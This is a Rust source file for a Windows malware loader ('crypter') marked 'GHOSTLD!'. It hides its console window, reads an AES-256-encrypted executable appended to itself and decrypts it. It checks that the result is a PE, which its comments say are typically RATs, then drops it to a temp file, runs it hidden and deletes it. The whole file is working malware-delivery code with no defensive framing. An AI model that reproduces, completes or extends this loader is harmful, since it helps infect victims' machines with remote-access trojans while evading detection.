
#![windows_subsystem = "windows"]

use std::os::windows::process::CommandExt; // <--- ADD THIS IMPORT
use std::process::Command;
use aes::Aes256;
use cbc::Decryptor;
use cipher::{block_padding::Pkcs7, BlockDecryptMut, KeyIvInit};
use std::fs;
use std::ptr::addr_of_mut;
use std::ffi::c_void;
use std::mem::size_of;

const MAGIC: &[u8; 8] = b"GHOSTLD!";

// Windows API structures for Unhooking
#[repr(C)]
struct IMAGE_DOS_HEADER {
    e_magic: u16,
    e_cblp: u16,
    e_cp: u16,
    e_crlc: u16,
    e_cparhdr: u16,
    e_minalloc: u16,
    e_maxalloc: u16,
    e_ss: u16,
    e_sp: u16,
    e_csum: u16,
    e_ip: u16,
    e_cs: u16,
    e_lfarlc: u16,
    e_ovno: u16,
    e_res: [u16; 4],
    e_oemid: u16,
    e_oeminfo: u16,
    e_res2: [u16; 10],
    e_lfanew: i32,
}

fn find_last(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    haystack.windows(needle.len()).rposition(|w| w == needle)
}

fn hex_decode(s: &[u8]) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(s.len() / 2);
    let mut i = 0;
    while i + 1 < s.len() {
        let hi = (s[i] as char).to_digit(16)?;
        let lo = (s[i + 1] as char).to_digit(16)?;
        out.push((hi * 16 + lo) as u8);
        i += 2;
    }
    Some(out)
}

#[cfg(windows)]
fn main() {
    // 1. Read self
    let exe_path = match std::env::current_exe() {
        Ok(p) => p,
        Err(_) => return,
    };
    let data = match fs::read(&exe_path) {
        Ok(d) => d,
        Err(_) => return,
    };

    // 2. Find our payload
    let pos = match find_last(&data, MAGIC) {
        Some(p) => p + MAGIC.len(),
        None => return,
    };

    // 3. Extract Key + IV + Ciphertext
    if pos + 80 > data.len() { return; } // Check bounds

    let key_hex = &data[pos..pos + 64];
    let iv = &data[pos + 64..pos + 80];
    let ciphertext = &data[pos + 80..];

    // 4. Decrypt Payload
    let key = match hex_decode(key_hex) {
        Some(k) if k.len() == 32 => k,
        _ => return,
    };

    let decryptor = match Decryptor::<Aes256>::new_from_slices(&key, iv) {
        Ok(d) => d,
        Err(_) => return,
    };

    let mut buf = vec![0u8; ciphertext.len()];
    let plaintext = match decryptor.decrypt_padded_b2b_mut::<Pkcs7>(ciphertext, &mut buf) {
        Ok(p) => {
            // --- ANTI-TAMPER: Check if it's a valid PE ---
            // RATs are PEs. If it doesn't start with MZ, kill it.
            if p.len() >= 2 && &p[0..2] != b"MZ" { return; }
            p.to_vec()
        },
        Err(_) => return,
    };

    // 5. Execute Payload
    // For RATs that hook heavily, we usually spawn a thread to wait
    // Here we just run it to keep it simple, but in RAM.
    let temp_name = format!("~{}.exe", std::process::id()); 
    let temp_path = std::env::temp_dir().join(temp_name);
    
    // WRITE payload to temp (Optional: You can do true RAM execution later)
    fs::write(&temp_path, &plaintext).ok();

    // Spawn Hidden
    use std::process::Command;
    if let Ok(mut child) = Command::new(&temp_path)
        .creation_flags(0x08000000) // CREATE_NO_WINDOW
        .spawn()
    {
        let _ = child.wait();
        // Self Delete
        let _ = fs::remove_file(&temp_path);
    }
}
